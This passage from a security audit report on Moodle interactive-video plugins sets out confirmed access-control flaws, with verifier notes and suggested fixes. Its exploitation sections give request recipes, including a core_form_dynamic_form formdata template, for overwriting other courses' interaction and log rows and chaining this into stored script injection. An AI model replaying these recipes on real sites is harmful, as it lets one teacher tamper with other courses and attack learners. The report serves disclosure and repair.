**How it fails:** Caller: any user holding mod/interactivevideo:addinstance in one context - archetype editingteacher/manager, i.e. an editing teacher in a single course, including their own sandbox course. Payload: open the audio-track interaction editor in their own activity, intercept the core_form_dynamic_form submit, and change only the hidden 'id' field to the interactivevideo_items.id of an interaction in someone else's course (ids are a site-wide sequence, so enumeration is trivial), leaving contextid pointing at their own module so check_access_for_dynamic_submission passes. Result: that foreign row is overwritten wholesale - its content, type, title, timestamp, courseid, cmid, annotationid and contextid columns are replaced with the attacker's values. Concretely: (a) destroy or deface any interaction in any course on the site; (b) retype a foreign interaction to 'audiotrack' and give it a content JSON of the attacker's choosing, which is then rendered to every learner in that course through the getcontent fragment - chain this with the unescaped url/id interpolation in amd/build/main.min.js.map (../src/main.js):204-216 to land script execution in a course the attacker has no role in; (c) set the foreign row's content to a non-JSON string so main.php:69 fatals for every learner loading that activity. classes/form.php:63 additionally runs $fs->delete_area_files($fromform->contextid, 'mod_interactivevideo', 'content', $fromform->id) before any of this, so the same request wipes the content file area for that itemid.

**Suggested fix:** Derive authority from the object. When id > 0, load the interactivevideo_items row first, resolve its course module through interactivevideo_util::resolve_instance_context($item->annotationid), require_login on that course module, require mod/interactivevideo:edit against that module context, and force $fromform->contextid, courseid, cmid and annotationid to the resolved values rather than accepting the posted ones. When id == 0 (insert), derive the module from the posted cmid/annotationid and check the capability there, then stamp the derived ids onto the new row. tests/dynamic_form_context_test.php in mod_interactivevideo shows the shape of the proof for the four forms already fixed there. Because base_form is the shared parent of fourteen local_iv* types, add the derivation as a new protected helper rather than changing any public base_form signature.

<details><summary>Independent verification</summary>

**Correction from the verifier:** The core claim stands unchanged: any user holding mod/interactivevideo:addinstance in one context can overwrite ANY row of {interactivevideo_items} site-wide, because the capability is checked against a caller-supplied `contextid` while the row is chosen by an independent caller-supplied `id`. Two details in the exploitation narrative need correcting:

(1) WRONG as written: "classes/form.php:63 ... so the same request wipes the content file area for that itemid." The delete_area_files call at classes/form.php:63 passes $fromform->contextid — the SAME caller-supplied contextid that check_access_for_dynamic_submission() validated. In the described attack (contextid = attacker's own module) the deletion therefore hits the ATTACKER's own file area with the victim's itemid, which normally matches no files. To wipe the victim's files the attacker would have to send the victim's contextid, which fails require_capability. Drop this sub-claim; it is not part of the impact.

(2) INCOMPLETE as written: to leave the hijacked row inside the victim's activity (impact (b), the stored-XSS delivery), the attacker must also send the victim's courseid/cmid/annotationid, since base_form.php:221-228 declares all three as ordinary hidden inputs written verbatim at base_form.php:171. Sending only `id` still overwrites the victim's row but re-parents it to the attacker's activity — destructive (impact (a)) rather than injective. Both variants are reachable; all four values are independent attacker inputs.

**Severity:** none — high is correct

VERIFIED, mechanism and location both correct.

Guard chain read end to end; nothing between the WS and the write re-derives the row:
- moodle 5.2 core: lib/form/classes/external/dynamic_form.php:65-75 — the only class-level gate is class_exists() + is_subclass_of(\core_form\dynamic_form::class). Any authenticated user with the ajax service can instantiate local_ivaudiotrack\form by name. Note this bypasses the plugin's licensing/enablement gate entirely (main.php:46 declares 'pro' => true, and interactivevideo_util::get_contenttype_class_map() filters on can_used()) — the class map is never consulted on this path, so the form is callable even where the content type is disabled or unlicensed.
- moodle 5.2 core: lib/form/classes/dynamic_form.php:64-71 — validate_context() + check_access_for_dynamic_submission(), both fed by get_context_for_dynamic_submission(). That is the entire authorisation.
- base_form.php:35-38 — get_context_for_dynamic_submission() returns context::instance_by_id($this->optional_param('contextid', null, PARAM_INT)). Caller-supplied, verbatim.
- base_form.php:43-45 — require_capability('mod/interactivevideo:addinstance', <that context>). db/access.php:31-40 gives it to manager + editingteacher; declared at CONTEXT_COURSE but require_capability walks the tree, so an editing teacher's own module or course context satisfies it.
- base_form.php:218-219 — hidden 'id', PARAM_INT, an ordinary form element. On the submit leg core parses $formdata from the request (external/dynamic_form.php:61) and does NOT resend the JS args, so contextid and id are two unrelated attacker-controlled values.
- base_form.php:169-171 — $fromform->id > 0 takes $DB->update_record('interactivevideo_items', $fromform). No SELECT of the row, no resolve of annotationid, no get_coursemodule_from_instance, no comparison against the authorised context anywhere in either file.
- classes/form.php:59 then :76 — a second update_record on the same id.

Column coverage confirmed against interactivevideo/db/install.xml:36-64: courseid, cmid, annotationid, contextid, type, title, timestamp, content, intg1-3 are all real columns and all arrive as form elements (base_form.php:212-242 plus classes/form.php:90-98, :131-186). moodle_database::update_record silently drops non-column properties (timestampassist, validatetracks), so no DB error masks the write.

Downstream impacts spot-checked and confirmed:
- Stored XSS chain is real. amd/build/main.min.js.map (../src/main.js):204-216 interpolates ${item.url} and ${item.id} straight into an HTML template string with no escaping (item.formattedlabel is the only value laundered, via format_string in classes/main.php:71). item.url comes verbatim from the row's content JSON.
- DoS variant is real. classes/main.php:68-69 does json_decode($content) then array_map(callable, $files); a non-JSON content makes json_decode return null and array_map(callable, null) is a TypeError under PHP 8 — fatal for every learner loading the activity.

Repo state: base_form.php is unmodified by any of the fork's security work (git log on that path shows only upstream commits 0c91e4e/3f378ad/0fc01a5; HEAD is 3a6507a on main). This matches the fork's own tracked open item #1, which flags base_form.php:34-44 as high and explicitly notes it was left out of the four-dynamic-forms fix because fourteen local_iv* content types extend it. local_ivaudiotrack\form is one of those fourteen and is a concrete, reachable instance of the defect, so filing it here is legitimate — but the fix belongs in base_form (derive the row, resolve its course module via interactivevideo_util::resolve_instance_context(), check the capability against THAT context, and force courseid/cmid/annotationid/contextid from the resolved module rather than from form data), with classes/form.php:63-74 then re-reading contextid from the resolved row instead of $fromform->contextid.

</details>

---

### [local_ivcourseactivity] Dynamic form writes any interactivevideo_items row on the site after checking the capability in a context the caller chose

**Where:** `classes/form.php:66-97 (write at :75, :80, :93); inherited gate at mod_interactivevideo/classes/form/base_form.php:35-45`  
**Verification verdict:** CONFIRMED (high confidence)

`local_ivcourseactivity\form` does not override `get_context_for_dynamic_submission()` or `check_access_for_dynamic_submission()`, so authorisation is `require_capability('mod/interactivevideo:addinstance', context::instance_by_id($_POST['contextid']))`. It then overrides `process_dynamic_submission()` and writes `$fromform` — whose `id`, `annotationid`, `courseid`, `cmid` and `contextid` are all hidden inputs re-read from the POST (base_form::standard_elements :212-228) — straight to `interactivevideo_items`. The row identified by the write is never checked against the context that authorised it. `$DB->update_record()` filters to real columns, and `contextid`, `annotationid`, `courseid`, `type`, `content`, `xp` and `text1` are all real columns of that table (db/install.xml), so every one of them is attacker-chosen.

**How it fails:** Caller: any user holding `mod/interactivevideo:addinstance` in any single course context (default editingteacher). Send: POST to `core_form_dynamic_form` with `form=local_ivcourseactivity\form`, a valid sesskey, and formdata `contextid=<course context where I am a teacher>&id=<id of an interactivevideo_items row in a victim course>&annotationid=<victim IV instance id>&courseid=<victim course>&type=courseactivity&title=…&content=<arbitrary HTML>&xp=…`. `check_access_for_dynamic_submission()` passes against my own course; `process_dynamic_submission()` takes the `$fromform->id > 0` branch at :72 and `update_record` overwrites the victim's interaction. Result: (a) arbitrary rewrite/defacement of any interaction in any course on the site, including its `content`, which the editor stores with `noclean => 1` (base_form::editor_options :581-588) and which is rendered to every learner in that activity — stored XSS in a course I have no role in; (b) `contextid` is writable, so pointing a row at a victim context makes `local_ivcourseactivity\main::get_content()` (classes/main.php:65-70) run `file_rewrite_pluginfile_urls($content, …, $contextid, 'mod_interactivevideo', 'content', $id)` against that foreign context, turning the row into a read primitive for files stored there; (c) with `id=0` the insert branch (:80) plants a new interaction into any activity named by `annotationid`. Note the pending base_form remediation tracked in the repo CLAUDE.md will NOT reach this file: `local_ivcourseactivity\form` replaces `process_dynamic_submission()` wholesale rather than calling the parent.

**Suggested fix:** Derive the context from the object, not from the payload: resolve the item by `id` (or the target activity by `annotationid` when `id == 0`) with `interactivevideo_util::resolve_instance_context()`, require `mod/interactivevideo:edit` on that module context, and force `contextid`, `courseid`, `cmid` and `annotationid` onto the write from the resolved course module instead of accepting them from form data. Refuse when the posted `id` resolves to an annotationid other than the authorised one.

<details><summary>Independent verification</summary>

**Correction from the verifier:** `local_ivcourseactivity\form` (classes/form.php:66-97) inherits base_form's caller-chosen gate — `get_context_for_dynamic_submission()` returns `\context::instance_by_id($this->optional_param('contextid'))` (mod classes/form/base_form.php:35-38) and `check_access_for_dynamic_submission()` checks `mod/interactivevideo:addinstance` against it (:43-45) — and no override exists in the plugin (grep across the repo returns nothing). Its `process_dynamic_submission()` then writes `$fromform` — whose `id`, `contextid`, `courseid`, `cmid`, `annotationid` and `type` are hidden inputs re-read from the POST (base_form.php:212-228) — to `interactivevideo_items` at :75 (update) and :80 (insert), with no check that the row named by `id` belongs to the context that authorised the call. All of those names are real columns (mod db/install.xml:37-64), and `update_record` keeps exactly the keys that are columns (lib/dml/pgsql_native_moodle_database.php:1378-1395), so every one is attacker-chosen. Any user with `mod/interactivevideo:addinstance` in one course (CONTEXT_COURSE, editingteacher/manager by default, mod db/access.php:31-40) can therefore rewrite or repoint any interaction row on the site, or insert one into any activity via `annotationid`. Two corrections to the stated impact: (1) the plugin's OWN renderer is not the XSS sink — `local_ivcourseactivity\main::get_content()` (classes/main.php:66-76) calls `format_text` without `noclean`, so content rendered as type `courseactivity` is purified; the XSS is reachable anyway because `type` is writable and `interactivevideo_output_fragment_getcontent()` resolves the handler from the ROW's own type (mod lib.php:1370-1376), so setting `type='richtext'` on the victim row routes rendering to `ivplugin_richtext\main::get_content()`, which sets `$options->noclean = true` (plugins/richtext/classes/main.php:200-204). (2) The `contextid` write is not a cross-course file READ primitive: `file_rewrite_pluginfile_urls` only builds URLs, and `interactivevideo_pluginfile()` (mod lib.php:498-519) runs `require_login($course, true, $cm)` in the target module's own context before serving `content`, so the attacker gains no read they did not already have. The genuine extra primitive runs the other way: `file_save_draft_area_files($draftitemid, $fromform->contextid, 'mod_interactivevideo', 'content', $fromform->id, …)` at classes/form.php:84-92 stores the attacker's draft files into any context id they name, and — because that function synchronises the area to the draft — an empty draft posted with a victim `id`/`contextid` deletes the files already in that area.

**Severity:** none — high stands

Verified, not refuted. Chain checked end to end:

1. Reachability. `core_form_dynamic_form` (moodle-502/public/lib/form/classes/external/dynamic_form.php:52-75) accepts ANY class that is a subclass of `\core_form\dynamic_form`; there is no allowlist. It constructs the form with `$isajaxsubmission = true`, and `core_form\dynamic_form::__construct` (lib/form/classes/dynamic_form.php:51-73) runs `external_api::validate_context($this->get_context_for_dynamic_submission())` then `$this->check_access_for_dynamic_submission()` — both against the caller's posted `contextid`. Nothing else gates the call.

2. No override. `grep -rn "get_context_for_dynamic_submission\|check_access_for_dynamic_submission" ivcourseactivity` returns nothing, so the gate is base_form's verbatim.

3. The write. classes/form.php:66-97 as cited. `$fromform->id > 0` takes `update_record` at :75; `id=0` takes `insert_record` at :80. Confirmed `update_record` filters to real columns only (so the junk form fields are dropped and the column set the attacker controls is exactly courseid/cmid/annotationid/timestamp/title/iframeurl/content/xp/displayoptions/type/contentid/hascompletion/completiontracking/advanced/intg1-3/char1-3/text1-3/contextid/requiremintime).

4. Validation is not a barrier. `helper::validation` (classes/helper.php:249-254) requires only a non-empty `text1`; `title`'s `addRule(..., 'client')` is client-side only. `helper::add_elements` calls `get_fast_modinfo($PAGE->course)`, and `$PAGE` was set from the caller's own context by `validate_context`, so the definition pass succeeds normally for the attacker's own course while the write targets another.

5. `set_data_for_dynamic_submission` → `helper::prepare_data` (:289-310) touches only posted values and the caller's own draft area, so it does not throw on a foreign `id`.

Correction to the finding's remediation note: "the pending base_form remediation will NOT reach this file" is only half right. The GATE is inherited and unoverridden, so a base_form fix that derives the context from the row (`id`/`annotationid`) and checks the capability there does close this plugin too. What would not be inherited is a fix implemented inside `base_form::process_dynamic_submission` (e.g. forcing derived ids onto the write), because this class replaces that method wholesale — so the base_form change must land in `get_context_for_dynamic_submission()`/`check_access_for_dynamic_submission()`, not only in the write, or the fourteen `local_iv*` subclasses that override the write stay open. Worth stating explicitly in the base_form fix, since it decides whether the whole family is covered by one change.

Files read: ivcourseactivity/{classes/form.php,classes/helper.php,classes/main.php,version.php}; interactivevideo/{classes/form/base_form.php,lib.php,db/install.xml,db/access.php,plugins/richtext/classes/main.php}; moodle 5.2 core: lib/form/classes/{dynamic_form.php,external/dynamic_form.php}; moodle 5.2 core: lib/dml/pgsql_native_moodle_database.php.

</details>

---

### [local_ivcourseactivity] Same caller-supplied-context write against flexbook_items

**Where:** `classes/fbform.php:66-100 (write at :76, :81, :94); inherited gate at mod_flexbook/classes/form/base_form.php:35-45`  
**Verification verdict:** CONFIRMED (high confidence)

`local_ivcourseactivity\fbform` inherits the identical pattern from `mod_flexbook\form\base_form`: the capability checked is `mod/flexbook:addinstance` against `context::instance_by_id($_POST['contextid'])`, while `$fromform->id`, `annotationid`, `courseid` and `contextid` arrive as hidden inputs and identify the `flexbook_items` row that is written. `file_save_draft_area_files()` at :85-93 then saves into `$fromform->contextid` under `$fromform->id`.

**How it fails:** Caller: any user with `mod/flexbook:addinstance` in one course. Send the same `core_form_dynamic_form` POST with `form=local_ivcourseactivity\fbform`, `contextid` set to their own course context and `id` set to a flexbook item id belonging to another course. The `$fromform->id > 0` branch at :73 updates that foreign row. Result: cross-course rewrite of flexbook interaction content (again with `noclean => 1` editor content), and an insert path at :81 that plants items into any flexbook named by `annotationid`.

**Suggested fix:** Same shape as above, resolved against mod_flexbook's own course module helper and `mod/flexbook:edit` on the derived module context.

<details><summary>Independent verification</summary>

**Correction from the verifier:** local_ivcourseactivity\fbform (classes/fbform.php:66-100) inherits mod_flexbook\form\base_form's caller-supplied-context gate (base_form.php:35-37 context from optional_param('contextid'), :43-44 require_capability('mod/flexbook:addinstance') against it) and overrides neither method. On the submit leg contextid, id, courseid, cmid and annotationid are all plain hidden elements (base_form.php:398-416), so fbform writes flexbook_items rows identified entirely by caller-supplied ids: update at :76, insert at :81, file_save_draft_area_files + second update at :85-94. No row is loaded and no ownership check is made. base_form::validation() (:746-769) and both pre_processing_data() implementations constrain none of these. Exploitation: any user holding mod/flexbook:addinstance in one course POSTs core_form_dynamic_form with form=local_ivcourseactivity\fbform, contextid = their own course context (so the capability check passes), and id = a flexbook_items row id belonging to another course; the :73 branch overwrites that foreign row, and base_form::data_post_processing() (:302-312) re-reads and returns it, echoing the result back. Two corrections to the original claim: (1) contextid must be the ATTACKER's context, since that is the value the capability is checked against, so the foreign row is rewritten carrying the attacker's contextid/courseid/cmid/annotationid and the files saved at :85-93 land in the attacker's context and will not resolve for the victim's readers — the primitive is a cross-course content overwrite / row hijack (with noclean=>1 scriptable HTML at base_form.php:783), not a file-carrying rewrite; (2) the identical unscoped write also exists in the parent, mod_flexbook/classes/form/base_form.php:320-333, so the fix must land in the parent's context derivation, not in fbform alone. Precondition: mod_flexbook installed. The content type's 'pro' => true flag (main.php:47) is not a gate — core_form_dynamic_form (lib/form/classes/external/dynamic_form.php:65-76) accepts any core_form\dynamic_form subclass and never consults get_property().

**Severity:** Keep high, but note medium is defensible: exploitation requires mod/flexbook:addinstance (CONTEXT_COURSE, editingteacher/manager archetypes), not a common capability, which literally matches the rubric's medium tier ("requires a real capability but is scoped wrongly"). High is justified because the effect crosses the course boundary into any course on the site and the overwritten field carries RISK_XSS content under noclean => 1, and because the fleet rated the four structurally identical mod_interactivevideo dynamic forms high.

Verified line by line. Confirmed: fbform.php:26 extends the flexbook base_form and overrides neither get_context_for_dynamic_submission nor check_access_for_dynamic_submission (grep: no match). base_form.php:35-37/:43-44 is the only gate, and lib/form/classes/dynamic_form.php:70 shows the base constructor is what invokes it, so nothing else runs first. lib/form/classes/external/dynamic_form.php:65-76 confirms reachability for any authenticated caller with the capability somewhere. base_form.php:398-416 confirms all five ids are caller-controlled hidden inputs. mod_flexbook/db/install.xml:30-59 confirms flexbook_items carries courseid/cmid/annotationid/contextid/content columns, so update_record with the submitted object succeeds rather than erroring. base_form.php:783 confirms noclean => 1. Nothing in the chain scopes the write to the authorised context. Also worth flagging while here: the set_data path, helper::prepare_data() (classes/helper.php:289-310), calls file_prepare_draft_area with the caller's contextid and caller's id — checked, and it is NOT a cross-context read, because contextid is the capability-checked one, so files fetched are always from the attacker's own context.

</details>

---

### [local_ivform] submitform_form: submissionid from form data overwrites an arbitrary interactivevideo_log row, in any course, and re-owns it to the attacker

**Where:** `ivform/classes/submitform_form.php:45-48 (context from caller), 179-186 (capability against that context), 977 (raw ajaxformdata), 984-995, 998-1005 (submissionid becomes the row id), 1110 (update_record)`  
**Verification verdict:** CONFIRMED (high confidence)

STILL PRESENT — unchanged. This is the exact defect class the fleet rule names. get_context_for_dynamic_submission() at :45-48 returns `\context::instance_by_id($this->optional_param('contextid', …))` — a value the caller sends. check_access_for_dynamic_submission() at :179-186 then requires mod/interactivevideo:addinstance (or mod/flexbook:addinstance) against THAT context. But the object actually written is chosen by a different caller-supplied value: `$submissionid = $data['submissionid'] ?? 0` at :998, assigned to `$data['id']` at :1004 and used as the primary key of `$DB->update_record($logtable, $data)` at :1110. Nothing ever checks that the target row belongs to the authorised context, to the authorised activity, or to $USER. On the submit leg core does not resend the JS `args` — every one of these arrives as an editable hidden input (declared at :290-315). Worse, `$data` is the raw `$this->_ajaxformdata` (:977), so update_record writes every log column the attacker chooses to include (text1/text2/text3, char2..char6, intg1..intg6, completionid, attachments), plus userid = $USER->id (:984), cmid (:992), annotationid (:993), char1='form' (:995) and both timestamps (:985-986).

**How it fails:** Who: anyone holding mod/interactivevideo:addinstance (editingteacher or manager, per mod db/access.php:31-38) in ONE course — or mod/flexbook:addinstance for the flexbook table. What they send: open a form interaction they legitimately own, then repost the DynamicForm payload with `contextid` = their own module context (this passes validate_context and require_capability), `submissionid` = any interactivevideo_log row id on the site, and extra keys `text2`, `char3`, `intg1`, … as desired. What they change: that row — belonging to a learner in a course the attacker cannot even see — is rewritten with the attacker's userid, the attacker's cmid/annotationid and the attacker's text1, and its other columns are clobbered. Because interactivevideo_log doubles as per-user storage for every content type, the collateral is not limited to forms: an H5P resume state, a PDF reader position, a quiz answer or an analytics watch record is destroyed and silently re-attributed. Walking the id space is a site-wide destructive write and a data-integrity break in every course. The insert branch at :1002 is the same shape with `cmid`/`annotationid` unvalidated, so a fabricated log row can also be planted against any instance.

**Suggested fix:** When `submissionid` is non-zero, load the row first and require `(int)$row->userid === (int)$USER->id`; derive the course module from `$row->cmid` (instance id) and check the capability against THAT module context rather than against the posted `contextid`. On the insert branch, derive cmid/annotationid from the item being answered — look the interactivevideo_items row up by the posted `id` and take its own instance — instead of trusting `$data['annotationid']`. And build the write from `$this->get_data()` with an explicit column allowlist, never from `$this->_ajaxformdata`.

<details><summary>Independent verification</summary>

**Severity:** Keep high, with a caveat. By the literal rubric this sits between medium ("requires a real capability but is scoped wrongly" — the caller must hold mod/interactivevideo:addinstance, i.e. editingteacher/manager, so it is not a :view-only user) and high. High is justified by blast radius: a single course's editing teacher can overwrite and re-own ANY interactivevideo_log row on the site, and that table is per-user storage for every content type (H5P resume state, PDF page, analytics watch data), so the collateral is site-wide destructive and reaches learners in courses the attacker cannot see.

VERIFIED — every element of the claim holds against the code as shipped in this copy; all cited line numbers are accurate.

1. Caller-supplied authority (submitform_form.php:45-48): get_context_for_dynamic_submission() returns \context::instance_by_id($this->optional_param('contextid', null, PARAM_INT), MUST_EXIST). Nothing constrains the context level or ties it to any object.

2. Capability checked against that context only (:179-186): require_capability('mod/flexbook:addinstance'|'mod/interactivevideo:addinstance', $context). Confirmed this is the ONLY gate: core calls external_api::validate_context($this->get_context_for_dynamic_submission()) then $this->check_access_for_dynamic_submission() from \core_form\dynamic_form::__construct (moodle 5.1 core: lib/form/classes/dynamic_form.php:68-70), before process_dynamic_submission() is reached (moodle 5.1 core: lib/form/classes/external/dynamic_form.php:71-76). Grepped the whole plugin: this is the only check_access_for_dynamic_submission in submitform_form.php (:179) and there is no subclass overriding it — the AMD client names this exact class (amd/build/form_context.min.js: SUBMITFORM_FORM="local_ivform\\submitform_form").

3. The object written is a different caller-supplied id (:998-1005): $submissionid = $data['submissionid'] ?? 0; if non-zero it is assigned straight to $data['id'] and used as the primary key at :1110 $DB->update_record($logtable, $data). Searched every occurrence of "submissionid" in classes/ (:68, :72, :85, :142, :155, :296-297, :922, :998-1005, :1105) — nowhere is the target row loaded, nor compared to $USER->id, to the authorised context, or to the annotationid/cmid. update_record on a foreign id succeeds silently.

4. Raw payload / arbitrary column write confirmed. :977 $data = $this->_ajaxformdata, and _ajaxformdata is the verbatim parse_str() of the client's formdata string (external/dynamic_form.php:60 parse_str($params['formdata'], $formdata); formslib.php:212 $this->_ajaxformdata = $ajaxformdata) — process_dynamic_submission never goes through get_data()/exportValues, so undeclared POST keys survive. pgsql_native_moodle_database::update_record() drops keys that are not columns but writes every key that is one; install.xml for interactivevideo_log declares userid, cmid, annotationid, completionid, attachments, intg1-6, char1-6, text1-3, timecreated, timemodified — exactly the set named in the finding. The forced values are also as claimed: userid=$USER->id (:984), timecreated/timemodified (:985-986), cmid=(int)$data['annotationid'] and annotationid=(int)$data['id'] (:992-993, evaluated before :1004 so the ordering in the claim is right), char1='form' (:995), text1=json_encode($data) (:1103, 1108).

5. Reachability past validation: is_validated() must pass, but formjson is PARAM_RAW and caller-supplied (:317-318, read raw at :979 and :1124). Sending formjson='[]' defines zero fields, so definition() adds no rules and validation() (:1122+) iterates empty arrays — validation is vacuous. Required-field rules that do exist are client-side only ('client' at :916). set_data_for_dynamic_submission() runs first (:55-172) and only reads files from the caller's own context, so it does not block. All hidden inputs the attack needs (contextid, submissionid, completionid, id, courseid, annotationid, cmid, isflexbook) are declared at :290-315 and are ordinary editable POST fields on the submit leg.

6. Attacker set verified: mod/interactivevideo:addinstance is declared with archetypes manager + editingteacher at CONTEXT_COURSE (interactivevideo/db/access.php:31-40). So the caller must be an editing teacher/manager somewhere — matching the finding's stated "who". Note the corollary I could not use to refute but which is worth recording: because check_access demands an editing capability, an ordinary learner cannot drive this form at all through core's endpoint, even though amd/build/form_player.min.js:141 loads this same class for the learner submission path. That does not weaken the finding (it confirms the attacker is a teacher, as stated); it does mean the "who" is teacher-only and not any enrolled user.

7. Insert branch confirmed too (:999-1002): with submissionid absent, insert_record($logtable, $insertdata) plants a row whose cmid/annotationid come straight from the payload, unvalidated against the authorised context.

Refutation attempts that failed: (a) hoping core filters _ajaxformdata — it does not; (b) hoping validate_context/require_login constrains the target — it constrains only the caller's own context; (c) hoping update_record rejects a foreign row or unknown fields — it silently updates and silently drops only non-columns; (d) hoping validation() or set_data_for_dynamic_submission() dereferences the submission and would fail on a foreign row — set_data's file lookup at :81-86 uses the caller's context with the foreign itemid and simply returns nothing; (e) looking for a second, stricter access check in a subclass or in is_flexbook_submission() (:948-966) — that helper only decides which table/component to use and, in the non-flexbook path, does not validate that the supplied context is an interactivevideo module at all.

Suggested fix shape, consistent with the fleet rule: load the target log row first, derive the course module from its own cmid (an interactivevideo INSTANCE id, per this codebase's trap) via get_coursemodule_from_instance(), check the capability against THAT module context, refuse when the row's userid is not $USER->id (or require a report/edit capability on that module for teacher edits), and build the update payload from an allowlist of columns instead of passing _ajaxformdata to update_record.

</details>

---

### [local_ivplaylist] Playlist edit form inherits base_form's caller-supplied context, giving any teacher write access to every interactivevideo_items row on the site

**Where:** `ivplaylist/classes/form.php:26 (class declaration); inherited behaviour at mod classes/form/base_form.php:35-45, :64-69 and :169-176`  
**Verification verdict:** CONFIRMED (high confidence)

local_ivplaylist\form extends \mod_interactivevideo\form\base_form and overrides definition(), set_data_for_dynamic_submission(), validation() and pre_processing_data() — but not get_context_for_dynamic_submission() and not check_access_for_dynamic_submission(). So the capability that gates the submission is mod/interactivevideo:addinstance checked against \context::instance_by_id($this->optional_param('contextid')), i.e. a context number the caller sends, while the row that actually gets written is identified by a completely separate set of caller-sent hidden inputs: id, courseid, cmid and annotationid (declared as hidden elements at base_form.php:212-228, read at :64-69, written at :169-176). Two different caller-supplied ids, one checked and one used.

**How it fails:** Caller: any user holding mod/interactivevideo:addinstance in ONE context — the default editingteacher or manager in a single course, including a personal sandbox course.

Send: POST /lib/ajax/service.php with methodname core_form_dynamic_form, form=local_ivplaylist\\form, and a formdata query string in which contextid is the attacker's OWN module context (so check_access passes) while id, annotationid, courseid and cmid point at a row in a different course. core_form\external\dynamic_form::execute instantiates the class, runs check_access_for_dynamic_submission() against the attacker's context, and then calls process_dynamic_submission(), which at base_form.php:169-171 takes the `id > 0` branch and issues $DB->update_record('interactivevideo_items', $fromform).

Get: arbitrary overwrite of ANY interactivevideo_items row site-wide. `type` is itself one of the hidden inputs (base_form.php:215-216), so the attacker is not limited to playlist rows: pointing `id` at a quiz, H5P or contentbank interaction in another teacher's course rewrites its columns and can flip its type, destroying the interaction and its learner-facing content. Setting id=0 instead inserts a new interaction into that foreign activity, the same primitive as finding 1 but reached through the form. Because the row's advanced/xp/hascompletion/completiontracking all come from the same payload, this also reaches the completion-denominator effect described in finding 1.

Secondary: definition() at :89 builds the interactive-video autocomplete from get_fast_modinfo($PAGE->course), where $PAGE->course follows the caller-supplied context, so the load leg enumerates the named course's interactive videos and their section names.

**Suggested fix:** Override get_context_for_dynamic_submission() in classes/form.php to derive the context from the object: when id > 0 use interactivevideo_util::resolve_item_context($id); when id == 0 use interactivevideo_util::resolve_instance_context($annotationid). Then override check_access_for_dynamic_submission() to require mod/interactivevideo:edit against that derived context, and in pre_processing_data() force courseid/cmid/annotationid/contextid from the resolved cm and refuse any submitted id whose existing row does not belong to it. This is the fix already applied to the mod's four dynamic forms; tests/dynamic_form_context_test.php in the mod repo shows the shape of the proof. Note the mod's own base_form is still unfixed, so the same change is needed there or in every subclass.

<details><summary>Independent verification</summary>

**Correction from the verifier:** local_ivplaylist\form (ivplaylist/classes/form.php:26) extends \mod_interactivevideo\form\base_form and overrides only set_data_for_dynamic_submission() (:31), definition() (:44), validation() (:150) and pre_processing_data() (:161). It inherits base_form's authorisation: the context is \context::instance_by_id($this->optional_param('contextid')) (base_form.php:35-37) and the only capability check is require_capability('mod/interactivevideo:addinstance', <that context>) (base_form.php:43-44), while the row written is identified by the independent caller-supplied hidden inputs id/courseid/cmid/annotationid/type (declared base_form.php:212-227, read :64-69, written :163-176). Core adds nothing: core_form\external\dynamic_form::execute() checks only is_subclass_of(\core_form\dynamic_form::class), and \core_form\dynamic_form::__construct() calls external_api::validate_context() + check_access_for_dynamic_submission() against that same caller-supplied context.

Exploitation (confirmed as stated): a user with mod/interactivevideo:addinstance in ONE course (editingteacher/manager per db/access.php:31-40, incl. a sandbox course) POSTs to /lib/ajax/service.php with methodname core_form_dynamic_form, form=local_ivplaylist\form, and formdata carrying contextid = their own course/module context (so validate_context and check_access pass) while id, annotationid, courseid and cmid name a row in any other course. process_dynamic_submission() then runs $DB->update_record('interactivevideo_items', $fromform) on that foreign row; with id=0 it inserts a new interaction into the foreign activity instead. courseid, cmid, annotationid and type are all real columns of interactivevideo_items, so the row can be rewritten, re-homed into another activity, or have its type flipped (destroying the interaction's rendering), and content/char*/text* carry RISK_XSS-bearing HTML into the victim course. update_record's column filtering does not constrain this — every field involved is a genuine column.

CORRECTION — drop the secondary claim. definition():89 calls get_fast_modinfo($PAGE->course), but external_api::validate_context() (moodle public/lib/external/classes/external_api.php:520-522) runs require_login($course, ...) for the course resolved from the CHECKED contextid, which sets $PAGE->course. $PAGE->course therefore tracks the capability-checked context, not the separate caller-supplied courseid, so the load leg only enumerates interactive videos in a course the caller already holds addinstance in. There is no cross-course information disclosure on the load leg.

SCOPE NOTE — the defect lives in the parent, not in this plugin's own code. local_ivplaylist contributes nothing but the failure to override the two hooks, and it is one of fourteen local_iv* content types in the same position (already tracked as open item 1, classes/form/base_form.php:34-44, in the mod's CLAUDE.md). local_ivplaylist\form is nonetheless an independently reachable entry point, because the WS 'form' parameter names this concrete class, so the finding is correctly located; but fixing base_form (derive the module from the row's annotationid / from cmid via resolve_cm_context(), check mod/interactivevideo:edit against that, and force courseid/cmid/annotationid onto the write) closes this and all siblings at once.

**Severity:** Keep high, with a calibration caveat. By the letter of the rubric this sits between "medium: requires a real capability but is scoped wrongly" and "high", since the entry cost is an editingteacher-level capability rather than a common :view. High is the right call because the capability is needed in only one arbitrary context (a self-owned sandbox course suffices) while the resulting write is unbounded across every course on the site, which is escalation rather than mere mis-scoping. Not critical: it is not reachable by any authenticated user.

Verified against interactivevideo/.claude/worktrees/plugin-race-conditions-performance-84eb10/classes/form/base_form.php (branch main, HEAD 57c5008) and Moodle 5.2 core at moodle 5.2 core.

Guards checked and found absent or non-mitigating:
- local_ivplaylist/classes/form.php has no require_login/require_capability/has_capability anywhere (grep clean); no override of the two access hooks.
- core_form\external\dynamic_form::execute (public/lib/form/classes/external/dynamic_form.php:52-75): parse_str of caller formdata, class-exists + subclass check, then new $formclass(..., $formdata, true), set_data_for_dynamic_submission(), and on is_submitted()+is_validated() calls process_dynamic_submission() directly. No object-level check.
- \core_form\dynamic_form::__construct (public/lib/form/classes/dynamic_form.php:50-72): the isajaxsubmission branch calls external_api::validate_context(get_context_for_dynamic_submission()) then check_access_for_dynamic_submission() — both keyed on the caller's contextid.
- base_form::set_data_default() (:61-129) performs no DB read of the target row on the id>0 path, so nothing incidentally re-derives the row's real course/module.
- $DB->update_record() filters to real table columns, but courseid/cmid/annotationid/type/contextid are all declared in db/install.xml for interactivevideo_items, so filtering removes none of the attacker-controlled fields that matter.
- Sesskey is no barrier: /lib/ajax/service.php checks the caller's own sesskey.

The two-way test the fleet applies is failed exactly: capability checked against one caller-supplied id, object written by a different caller-supplied id.

</details>

---

### [local_ivpoll] No duplicate-vote check on the insert path: unlimited repeat votes per user (ballot stuffing and unbounded row growth)

**Where:** `ivpoll/classes/helper.php:199-214 (insert branch :212-214); insert at classes/external/submit_poll.php:121-125`  
**Verification verdict:** CONFIRMED (high confidence)

